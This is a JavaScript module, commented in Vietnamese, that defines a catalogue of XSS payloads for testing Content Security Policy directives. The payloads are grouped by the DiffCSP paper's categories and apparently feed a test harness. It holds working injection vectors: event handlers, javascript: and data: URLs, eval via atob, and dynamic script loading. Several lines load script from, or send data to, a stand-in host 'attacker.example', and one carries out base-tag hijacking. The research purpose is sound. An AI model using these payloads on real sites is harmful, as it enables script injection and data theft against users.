'use strict';
/**
 * Bộ payload XSS. Mỗi payload thuộc một "cách thực thi JS" trong grammar
 * Table II của DiffCSP ([HTML] Category #1..#8 và [JS] Category #1..#6),
 * cộng một số payload không thực thi JS nhưng gây hại khác (exfiltration,
 * base-tag hijack, nhúng frame ngoài) để đánh giá các directive ngoài script-src.
 *
 * J(id) là "JS snippet đơn giản" (giống fetch('[JS_INLINE_URL]') của bài báo):
 * nó báo về trang chính bằng postMessage, nên vẫn đo được kể cả khi chạy
 * trong frame khác origin (data:).
 */
const J = id => `top.postMessage('XSS:${id}','*')`;
const b64 = s => Buffer.from(s, 'utf8').toString('base64');
const A = 'https://attacker.example';
const enc = s => encodeURIComponent(s).replace(/'/g, '%27');

const PAYLOADS = [
  // ---- [HTML] Category #1: inline JS trong thẻ script (đối chứng: innerHTML không chạy <script>)
  { id: 'P01', cat: 'H1 script inline', html: `<script>${J('P01')}</script>`, kind: 'exec', note: 'innerHTML không thực thi <script> — đối chứng âm' },
  // ---- [HTML] Category #2: script src ngoài (đối chứng âm)
  { id: 'P02', cat: 'H2 script src', html: `<script src="${A}/x.js?id=P02"></script>`, kind: 'exec', note: 'đối chứng âm (innerHTML)' },
  // ---- [HTML] Category #4: event handler
  { id: 'P03', cat: 'H4 event handler', html: `<img src=x onerror="${J('P03')}">`, kind: 'exec' },
  { id: 'P04', cat: 'H4 event handler', html: `<svg onload="${J('P04')}"></svg>`, kind: 'exec' },
  { id: 'P05', cat: 'H4 event handler', html: `<details open ontoggle="${J('P05')}">x</details>`, kind: 'exec' },
  { id: 'P06', cat: 'H4 event handler', html: `<video><source onerror="${J('P06')}"></video>`, kind: 'exec' },
  { id: 'P07', cat: 'H4 event handler', html: `<iframe onload="${J('P07')}" style="display:none"></iframe>`, kind: 'exec' },
  { id: 'P08', cat: 'H4 event handler', html: `<svg><animate onbegin="${J('P08')}" attributeName=x dur=1s></animate></svg>`, kind: 'exec' },
  { id: 'P09', cat: 'H4 event handler', html: `<style onload="${J('P09')}"></style>`, kind: 'exec' },
  // ---- [HTML] Category #3: chuyển hướng tới scheme (javascript:, data:)
  { id: 'P10', cat: 'H3 javascript: URL', html: `<iframe src="javascript:${J('P10')}" style="display:none"></iframe>`, kind: 'exec', note: 'payload chuẩn của thử thách DOM/Reflected XSS' },
  { id: 'P11', cat: 'H3 javascript: URL', html: `<a id="xssclick" href="javascript:${J('P11')}">click</a>`, kind: 'exec', click: true, note: 'cần người dùng bấm (harness tự bấm)' },
  { id: 'P12', cat: 'H3 data: URL', html: `<iframe src="data:text/html,<script>${J('P12')}</script>" style="display:none"></iframe>`, kind: 'exec' },
  { id: 'P13', cat: 'H3 object/embed', html: `<object data="data:text/html,<script>${J('P13')}</script>"></object>`, kind: 'exec' },
  { id: 'P14', cat: 'H3 object/embed', html: `<embed src="data:text/html,<script>${J('P14')}</script>">`, kind: 'exec' },
  // ---- [HTML] Category #5: ghi vào frame (srcdoc kế thừa CSP)
  { id: 'P15', cat: 'H5 iframe srcdoc', html: `<iframe srcdoc="<script>${J('P15')}</script>" style="display:none"></iframe>`, kind: 'exec' },
  { id: 'P16', cat: 'H5 iframe srcdoc', html: `<iframe srcdoc="<img src=x onerror=&quot;${J('P16')}&quot;>" style="display:none"></iframe>`, kind: 'exec' },
  // ---- [HTML] Category #7 / [JS] Category #2: chuỗi → JS (eval, Function, setTimeout chuỗi)
  { id: 'P17', cat: 'JS2 eval', html: `<img src=x onerror="eval(atob('${b64(J('P17'))}'))">`, kind: 'exec', note: "cần cả 'unsafe-inline' và 'unsafe-eval'" },
  { id: 'P18', cat: 'JS2 eval', html: `<img src=x onerror="setTimeout('${J('P18').replace(/'/g, '\\x27')}')">`, kind: 'exec' },
  { id: 'P19', cat: 'H7 eval qua frame', html: `<iframe src="about:blank" onload="this.contentWindow.eval(atob('${b64(J('P19'))}'))" style="display:none"></iframe>`, kind: 'exec', note: 'DiffCSP Cause #1 (eval trong frame about:blank)' },
  // ---- [JS] Category #3: tạo script động (liên quan 'strict-dynamic')
  { id: 'P20', cat: 'JS3 script động', html: `<img src=x onerror="s=document.createElement('script');s.src='${A}/x.js?id=P20';document.body.append(s)">`, kind: 'exec' },
  { id: 'P21', cat: 'JS3 script động', html: `<img src=x onerror="s=document.createElement('script');s.src='data:text/javascript,${enc(J('P21'))}';document.body.append(s)">`, kind: 'exec' },
  { id: 'P22', cat: 'JS3 import() động', html: `<img src=x onerror="import('data:text/javascript,${enc(J('P22'))}')">`, kind: 'exec' },
  // ---- [JS] Category #5/#6: ghi tài liệu
  { id: 'P23', cat: 'JS6 ghi cửa sổ con', html: `<img src=x onerror="f=document.createElement('iframe');document.body.append(f);f.contentDocument.write('<script>${J('P23').replace(/'/g, '\\x27')}<\\/script>')">`, kind: 'exec', note: 'DiffCSP Cause #1/#6' },
  // ---- [HTML] Category #8: mở rộng tài liệu qua svg/template
  { id: 'P24', cat: 'H8 svg/template', html: `<svg><a id="xssclick" href="javascript:${J('P24')}"><text x="10" y="20">click</text></a></svg>`, kind: 'exec', click: true },
  // ---- Không thực thi JS nhưng vẫn gây hại (directive ngoài script-src)
  { id: 'P25', cat: 'Exfil qua img', html: `<img src="${A}/leak.png?id=P25&c=" style="display:none">`, kind: 'exfil', note: 'img-src' },
  { id: 'P26', cat: 'Exfil qua CSS', html: `<link rel="stylesheet" href="${A}/x.css?id=P26">`, kind: 'exfil', note: 'style-src' },
  { id: 'P27', cat: 'Nhúng frame ngoài', html: `<iframe src="${A}/frame.html?id=P27" style="display:none"></iframe>`, kind: 'frame', note: 'frame-src (clickjacking/phishing trong trang)' },
  { id: 'P28', cat: 'Base-tag hijack', html: `<base href="${A}/">`, kind: 'base', note: 'base-uri: lazy chunk tải sau đó trỏ sang attacker' },
];

/** Payload ngắn (≤60 ký tự) cho sink Track Order (máy chủ cắt chuỗi 60 ký tự). */
const SHORT_PAYLOADS = [
  { id: 'T1', cat: 'H3 javascript: URL', html: `<iframe src="javascript:${J('T1')}">`, kind: 'exec' },
  { id: 'T2', cat: 'H4 event handler', html: `<img src=x onerror=${J('T2')}>`, kind: 'exec' },
];

module.exports = { PAYLOADS, SHORT_PAYLOADS, J };
